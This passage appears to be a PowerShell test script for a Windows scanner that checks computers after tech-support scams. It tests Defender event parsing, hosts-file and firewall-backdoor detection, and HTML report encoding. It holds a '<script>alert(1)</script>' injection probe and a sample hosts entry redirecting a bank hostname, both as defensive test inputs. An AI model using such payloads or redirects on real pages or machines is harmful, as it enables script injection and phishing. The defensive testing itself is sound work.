Assert-True (Test-CompuTekDefenderConfigurationNoOp $defenderNoOpMessage) 'A Defender 5007 record with the same setting and value is supplemental noise, not an actionable security-control change'
Assert-True (-not (Test-CompuTekDefenderConfigurationNoOp ($defenderNoOpMessage -replace '0x0$','0x1'))) 'A Defender setting whose value actually changed remains actionable'
Assert-True (Test-CompuTekKnownGenDigitalHostsEntry '127.0.0.1 gen-webserver.internal www.gen-webserver.internal # gen digital helper server') 'The exact Gen Digital local helper hosts entry is retained as informational security-product configuration'
Assert-True (-not (Test-CompuTekKnownGenDigitalHostsEntry '203.0.113.25 bank.example.com # gen digital helper server')) 'A redirected public hostname is never suppressed by the Gen Digital hosts exception'
Assert-True (([regex]::Matches($postScamSource,'(?m)-and \$commandText -match \$suspiciousCommandRegex\)')).Count -eq 2 -and $postScamSource -match 'Severity ''Informational'' -Name "Common utility prefetch:') 'PowerShell Temp-path mentions and common 7-Zip/archiver Prefetch are supporting leads unless risky behavior is present'
Assert-True ($postScamSource -match 'Get-CompuTekThirdPartyAntivirusNames' -and $postScamSource -match 'Microsoft Defender preferences were unavailable while third-party antivirus is registered') 'Unavailable Defender preferences are a coverage note when another antivirus is registered'
Assert-True ($postScamSource -match 'Get-CompuTekEstablishedTcpConnections' -and $postScamSource -notmatch 'Get-NetTCPConnection -State Established -ErrorAction Stop') 'Post-scam network collection treats a normal empty established-connection query consistently'
Assert-True (Test-CompuTekTrustedScannerScriptPath 'C:\ProgramData\CompuTek\ScannerApp\Engine\1.4.26.0\CompuTek.Scanner.Common.psm1') 'PowerShell logging from the protected embedded scanner engine is recognized as scanner-generated evidence'
Assert-True (Test-CompuTekTrustedScannerScriptPath 'C:\Work\computek-system-scan-windows-app\scripts\PostScam_SystemIntegrityScanner.ps1') 'PowerShell logging from the scanner source tree is recognized during development tests'
Assert-True (-not (Test-CompuTekTrustedScannerScriptPath 'C:\Users\Victim\Downloads\CompuTek.Scanner.Common.psm1')) 'A scanner-named script in an untrusted folder is not suppressed'

$defenderDetected = [pscustomobject]@{Category='SecurityControl';Name='Microsoft Defender detection: Trojan:Win32/TestThreat';EventId=1116;Details='Detected';Data=@{'Threat Name'='Trojan:Win32/TestThreat';'Threat ID'='12345';'Severity Name'='Severe';'Category Name'='Trojan';Path='CmdLine:_C:\Program Files\TrustedApp\helper.exe process-text {"large":"content"}'}}
$defenderRemediated = [pscustomobject]@{Category='SecurityControl';Name='Microsoft Defender detection: Trojan:Win32/TestThreat';EventId=1117;Details='Remediated';Data=@{'Threat Name'='Trojan:Win32/TestThreat';'Threat ID'='12345';'Severity Name'='Severe';'Category Name'='Trojan';Path='CmdLine:_C:\Program Files\TrustedApp\helper.exe process-text {"large":"content"}';'Action Name'='Remove';'Additional Actions String'='No additional actions required';'Error Code'='0x00000000';'Error Description'='The operation completed successfully.'}}
$defenderReason = Get-CompuTekPostScamReason -Items @($defenderRemediated,$defenderDetected)
Assert-True ($defenderReason -match 'Severe Trojan' -and $defenderReason -match 'Threat ID: 12345' -and $defenderReason -match 'command line: C:\\Program Files\\TrustedApp\\helper\.exe process-text') 'Defender explanations identify the classification, threat ID, and concise affected command line'
Assert-True ($defenderReason -match 'recorded action: Remove' -and $defenderReason -match 'No additional actions required' -and $defenderReason -match '0x00000000' -and $defenderReason -match 'completed successfully') 'Defender explanations show whether remediation succeeded and whether more action is required'
Assert-True ((Get-CompuTekPostScamReviewStep -Items @($defenderDetected,$defenderRemediated)) -match 'command-line/content detection' -and (Get-CompuTekPostScamReviewStep -Items @($defenderDetected,$defenderRemediated)) -match 'not proof') 'Defender review guidance distinguishes a CmdLine alert from proof that the named EXE is infected'
$firewallReason = Get-CompuTekPostScamReason -Items @([pscustomobject]@{Category='FirewallBackdoor';Name='ncplayer.exe';Path='C:\Users\Victim\AppData\Roaming\NinjaRemote\ncplayer.exe';Details='action=Allow';Data=$null})
Assert-True ($firewallReason -match 'enabled inbound allow rule' -and $firewallReason -match 'user-writable') 'Firewall explanations state the exact risk created by an AppData executable'

$htmlTestPath = Join-Path $env:TEMP ('CompuTek-PostScam-' + [Guid]::NewGuid().ToString('N') + '.html')
try {
    $htmlFinding = [pscustomobject]@{Severity='High';Category='SecurityControl';Name='<script>alert(1)</script>';Occurrences=2;LatestTimeUtc='2026-08-28T18:00:00Z';Path='C:\Evidence\item.exe';WhyIncluded='Detected & blocked';WhatToCheck='Open protection history';TechnicalDetails='Event <1117>';Details='Detected & blocked';Sources='Defender'}
    [void](New-CompuTekPostScamHtmlReport -OutputPath $htmlTestPath -ActionableGroups @($htmlFinding) -SupplementalRecords @() -CollectionGaps @('Security log unavailable') -CoverageNotes @('Sysmon is optional and is not installed') -Cutoff ([datetime]'2026-08-21') -ComputerName 'TEST-PC')
    $htmlTestContent = Get-Content -LiteralPath $htmlTestPath -Raw
    Assert-True ($htmlTestContent -match '<!doctype html>' -and $htmlTestContent -match 'Technician review needed' -and $htmlTestContent -match '&lt;script&gt;alert\(1\)&lt;/script&gt;') 'The easy-to-read report is created and safely encodes collected evidence'
    Assert-True ($htmlTestContent -notmatch '<script>alert\(1\)</script>' -and $htmlTestContent -match 'What the technician should check' -and $htmlTestContent -match 'Technical evidence' -and $htmlTestContent -match 'Event &lt;1117&gt;') 'The HTML report separates plain-language reasons, technician checks, and safely encoded technical evidence'
    Assert-True ($htmlTestContent -match 'Collection failures' -and $htmlTestContent -match 'Security log unavailable' -and $htmlTestContent -match 'Coverage notes' -and $htmlTestContent -match 'Sysmon is optional') 'Actual collector failures and non-blocking telemetry coverage notes are reported separately'
} finally {
    Remove-Item -LiteralPath $htmlTestPath -Force -ErrorAction SilentlyContinue
}

$coverageOnlyHtmlPath = Join-Path $env:TEMP ('CompuTek-PostScam-Coverage-' + [Guid]::NewGuid().ToString('N') + '.html')
try {
    [void](New-CompuTekPostScamHtmlReport -OutputPath $coverageOnlyHtmlPath -ActionableGroups @() -SupplementalRecords @() -CollectionGaps @() -CoverageNotes @('Quick Assist event logging was not available') -Cutoff ([datetime]'2026-08-21') -ComputerName 'TEST-PC')
    $coverageOnlyHtml = Get-Content -LiteralPath $coverageOnlyHtmlPath -Raw
    Assert-True ($coverageOnlyHtml -match 'No focused warning indicators found' -and $coverageOnlyHtml -match 'They do not mean the scan failed' -and $coverageOnlyHtml -notmatch 'required checks failed') 'Optional telemetry limitations do not falsely label an otherwise complete scan as failed'
} finally {
    Remove-Item -LiteralPath $coverageOnlyHtmlPath -Force -ErrorAction SilentlyContinue
}

Assert-True ($postScamSource -match 'NoMatchingEventsFound' -and $postScamSource -match '\$remoteScan\.Warnings\)\) \{ Add-CoverageNote') 'No matching event records and partial folder-access notes are not treated as collector failures'
Assert-True ($postScamSource -match 'Quick Assist event logging was not available' -and $postScamSource -match "Add-CoverageNote 'Sysmon is not installed") 'Missing optional Quick Assist and Sysmon telemetry is recorded as a coverage note'

$eventTestLog = Join-Path $env:TEMP ('CompuTek-PostScam-EventTest-' + [Guid]::NewGuid().ToString('N') + '.log')
$script:TextLog = $eventTestLog
$script:Gaps = New-Object System.Collections.Generic.List[string]
$cutoff = [datetime]'2026-08-21'
try {
    function Get-WinEvent {
        param($FilterHashtable,$MaxEvents,$ErrorAction)
        Write-Error -Message 'No events were found that match the specified selection criteria.' -ErrorId 'NoMatchingEventsFound' -Category ObjectNotFound -ErrorAction Stop
    }
    $noEvents = @(Get-RecentEvents -LogName 'Test/Operational' -Ids @(1149))
    Assert-True ($noEvents.Count -eq 0 -and $script:Gaps.Count -eq 0) 'An enabled event log with zero matching records is a successful empty result, not a collection failure'

    function Get-WinEvent {
        param($FilterHashtable,$MaxEvents,$ErrorAction)
        throw [UnauthorizedAccessException]::new('Access is denied.')
    }
    $failedEvents = @(Get-RecentEvents -LogName 'Test/Operational' -Ids @(1149))
    Assert-True ($failedEvents.Count -eq 0 -and $script:Gaps.Count -eq 1 -and $script:Gaps[0] -match 'Access is denied') 'A real event-log read error remains a collection failure'
} finally {
    Remove-Item Function:\Get-WinEvent -Force -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath $eventTestLog -Force -ErrorAction SilentlyContinue
}

if ($script:Failures -gt 0) {
    Write-Host "$script:Failures test(s) failed." -ForegroundColor Red
    exit 1
}
Write-Host 'All scanner tests passed.' -ForegroundColor Green
exit 0
